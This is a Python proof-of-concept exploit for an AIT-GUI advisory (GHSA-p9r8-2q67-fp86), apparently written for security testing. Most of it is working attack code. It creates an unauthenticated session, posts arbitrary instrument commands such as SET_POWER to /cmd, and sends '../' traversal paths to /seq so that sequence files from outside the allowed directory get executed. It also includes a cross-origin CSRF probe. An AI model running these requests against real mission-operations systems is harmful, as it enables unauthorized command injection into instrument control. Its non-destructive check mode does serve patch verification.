#!/usr/bin/env python3
"""
AIT-GUI < 2.5.2 - unauthenticated command execution / CSRF / path traversal
GHSA-p9r8-2q67-fp86 (CVSS 9.4, no CVE assigned yet)

AIT-GUI (NASA AMMOS Instrument Toolkit GUI) is a browser-based mission-operations
console. Versions through 2.5.1 expose state-changing API endpoints with no
authentication, no CSRF protection, and (for /seq) a path traversal sink, and the
built-in WSGI server binds 0.0.0.0 instead of the configured host.

Impact (verified in an isolated lab, see README.md):
  * Unauthenticated attacker can create a session (GET /) and then:
      - POST /cmd           -> inject arbitrary instrument commands (e.g. NO_OP,
                               SET_POWER ...) into the AIT command system
      - POST /seq           -> execute an arbitrary sequence file outside SEQRoot
                               via ../ traversal (runs `ait-seq-send <attacker-path>`)
      - POST /messages etc. -> any state-changing endpoint
  * Cross-origin browser requests are not rejected (CSRF) in <=2.5.1; a malicious
    page visited by an operator can silently drive the API (2.5.2 returns 403).

This is a mission/domain command-injection primitive (not an OS-level RCE by
itself). Use only against systems you are authorized to test.

Usage:
  python3 exp.py check  http://target:8080            # non-destructive probe
  python3 exp.py exploit http://target:8080           # send NO_OP + traverse a seq file
  python3 exp.py cmd    http://target:8080 -c 'SET_POWER 1'
  python3 exp.py seq    http://target:8080 -p '../../etc/foo.seq'
  python3 exp.py csrf   http://target:8080            # show CSRF protection status
"""

import argparse
import http.cookiejar
import json
import sys
import urllib.error
import urllib.parse
import urllib.request

UA = "Mozilla/5.0 (AIT-GUI GHSA-p9r8-2q67-fp86 check)"


def make_opener():
    cj = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))


def request(op, base, method, path, data=None, origin=None, timeout=10):
    url = base.rstrip("/") + path
    headers = {"User-Agent": UA}
    if origin:
        headers["Origin"] = origin
    body = None
    if data is not None:
        body = urllib.parse.urlencode(data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        resp = op.open(req, timeout=timeout)
        return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def check(target):
    op = make_opener()
    base = target if target.startswith("http") else "http://" + target
    out = {"target": base, "ghsa": "GHSA-p9r8-2q67-fp86"}
    try:
        status, body = request(op, base, "GET", "/")
        out["get_root"] = status
        out["session_created"] = bool(status == 200 and any(isinstance(h, urllib.request.HTTPCookieProcessor) and len(h.cookiejar) > 0 for h in op.handlers))
        # State-changing endpoint accepts unauthenticated requests?
        status, body = request(op, base, "POST", "/cmd", {"command": "GHSA_PROBE_NONEXISTENT_CMD"})
        out["post_cmd_invalid"] = status  # 400 = endpoint reachable, rejected command; 401 = session required
        # CSRF posture: cross-origin state change on /seq
        status, body = request(op, base, "POST", "/seq", {"seqfile": "__nope__"}, origin="http://evil.example")
        out["post_seq_cross_origin"] = status  # 403 = patched; 200 = vulnerable (no CSRF)
        status, body = request(op, base, "GET", "/cmd/dict")
        out["cmd_dict"] = status
        try:
            out["commands"] = sorted(json.loads(body).keys()) if status == 200 else []
        except Exception:
            out["commands"] = []
        if out.get("session_created") and out.get("post_cmd_invalid") in (200, 400, 500) and out.get("post_seq_cross_origin") == 200:
            out["verdict"] = "VULNERABLE (2.5.1 behavior: unauth endpoints, no CSRF)"
        elif out.get("post_seq_cross_origin") == 403:
            out["verdict"] = "PATCHED (2.5.2 behavior: CSRF enforced)"
        else:
            out["verdict"] = "INCONCLUSIVE"
    except Exception as e:
        out["error"] = str(e)
        out["verdict"] = "UNREACHABLE"
    return out


def exploit(target, command=None, seqfile=None):
    op = make_opener()
    base = target if target.startswith("http") else "http://" + target
    out = {"target": base}
    request(op, base, "GET", "/")  # create unauth session
    if command is not None:
        status, body = request(op, base, "POST", "/cmd", {"command": command})
        out["cmd"] = command
        out["cmd_status"] = status
    if seqfile is not None:
        status, body = request(op, base, "POST", "/seq", {"seqfile": seqfile})
        out["seqfile"] = seqfile
        out["seq_status"] = status
    return out


def main():
    ap = argparse.ArgumentParser(description="AIT-GUI GHSA-p9r8-2q67-fp86 unauth command/CSRF/traversal")
    ap.add_argument("mode", choices=["check", "exploit", "cmd", "seq", "csrf"])
    ap.add_argument("target", help="http://host:port")
    ap.add_argument("-c", "--command", default=None, help="command to inject (exploit/cmd)")
    ap.add_argument("-p", "--path", default=None, help="seqfile path incl. traversal (exploit/seq)")
    ap.add_argument("-o", "--output", default=None, help="write JSON result")
    args = ap.parse_args()

    if args.mode == "check":
        res = check(args.target)
    elif args.mode == "csrf":
        op = make_opener()
        base = args.target if args.target.startswith("http") else "http://" + args.target
        request(op, base, "GET", "/")
        status, _ = request(op, base, "POST", "/seq", {"seqfile": "__csrf_probe__"}, origin="http://evil.example")
        res = {"target": base, "cross_origin_seq_status": status,
               "verdict": "PATCHED (403 CSRF)" if status == 403 else "VULNERABLE (state change accepted cross-origin)"}
    elif args.mode == "cmd":
        res = exploit(args.target, command=args.command or "NO_OP")
    elif args.mode == "seq":
        res = exploit(args.target, seqfile=args.path or "../outside.seq")
    else:
        res = exploit(args.target, command=args.command or "NO_OP", seqfile=args.path or "../outside.seq")

    print(json.dumps(res, indent=2, ensure_ascii=False))
    if args.output:
        with open(args.output, "w") as f:
            json.dump(res, f, indent=2)
    sys.exit(0)


if __name__ == "__main__":
    main()
